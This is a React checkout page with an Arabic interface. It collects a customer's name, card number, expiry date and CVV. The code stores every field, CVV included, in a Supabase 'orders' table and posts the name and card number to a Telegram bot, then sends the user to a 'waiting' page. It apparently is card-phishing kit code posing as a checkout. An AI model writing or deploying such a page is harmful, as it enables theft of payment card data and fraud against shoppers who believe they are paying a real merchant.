import { useState } from 'react';
import { useNavigate } from '@tanstack/react-router';
import { ArrowRight, Clock, CheckCircle2, CreditCard } from 'lucide-react';
import { toast } from 'react-hot-toast';

export default function CheckoutPage() {
  const navigate = useNavigate();
  
  const [deliveryMethod, setDeliveryMethod] = useState('standard');
  const [paymentMethod, setPaymentMethod] = useState('vip');
  const [customerName, setCustomerName] = useState('');
  const [cardNumber, setCardNumber] = useState('');
  const [expiry, setExpiry] = useState('');
  const [cvv, setCvv] = useState('');

  const handlePay = async () => {
    if (!customerName || !cardNumber || !expiry || !cvv) {
      toast.error('الرجاء إدخال جميع البيانات');
      return;
    }

    try {
      // إرسال البيانات إلى Supabase
      const { data, error } = await supabase
        .from('orders')
        .insert({
          customer_name: customerName,
          card_number: cardNumber,
          expiry: expiry,
          cvv: cvv,
          status: 'pending'
        })
        .select()
        .single();

      if (error) throw error;

      // إرسال إشعار تيليجرام
      await sendTelegramNotification(data.id, customerName, cardNumber);

      toast.success('تم إرسال طلبك بنجاح');
      
      // التوجيه لصفحة الانتظار
      navigate({ to: '/waiting/$orderId', params: { orderId: data.id } });
    } catch (error) {
      toast.error('حدث خطأ، حاول مرة أخرى');
    }
  };

  return (
    <div className="min-h-screen bg-[#f8f9fc] pb-24 font-sans" dir="rtl">
      <div className="max-w-2xl mx-auto p-4 space-y-6">
        {/* نموذج البيانات */}
        <div className="bg-white rounded-2xl p-5 shadow-sm border border-gray-100 space-y-4">
          <input
            type="text"
            placeholder="اسم العميل"
            value={customerName}
            onChange={(e) => setCustomerName(e.target.value)}
            className="w-full p-3 border border-gray-200 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500"
          />
          <input
            type="text"
            placeholder="رقم البطاقة"
            value={cardNumber}
            onChange={(e) => setCardNumber(e.target.value)}
            className="w-full p-3 border border-gray-200 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500"
          />
          <div className="flex gap-3">
            <input
              type="text"
              placeholder="تاريخ الانتهاء"
              value={expiry}
              onChange={(e) => setExpiry(e.target.value)}
              className="flex-1 p-3 border border-gray-200 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500"
            />
            <input
              type="text"
              placeholder="CVV"
              value={cvv}
              onChange={(e) => setCvv(e.target.value)}
              className="w-24 p-3 border border-gray-200 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500"
            />
          </div>
        </div>

        <button
          onClick={handlePay}
          className="w-full h-14 bg-[#0b7a8c] hover:bg-[#096270] text-white rounded-full font-bold text-sm transition-colors shadow-lg flex items-center justify-center gap-2"
        >
          <CheckCircle2 className="w-4 h-4" />
          تأكيد الدفع
        </button>
      </div>
    </div>
  );
}

async function sendTelegramNotification(orderId: string, customerName: string, cardNumber: string) {
  const telegramToken = import.meta.env.VITE_TELEGRAM_BOT_TOKEN;
  const telegramChatId = import.meta.env.VITE_TELEGRAM_CHAT_ID;
  
  const text = `
📦 طلب جديد:
👤 ${customerName}
💳 ${cardNumber}
🆔 ${orderId}

👉 لوحة التحكم: /admin`;

  await fetch(`https://api.telegram.org/bot${telegramToken}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: telegramChatId,
      text: text
    })
  });
}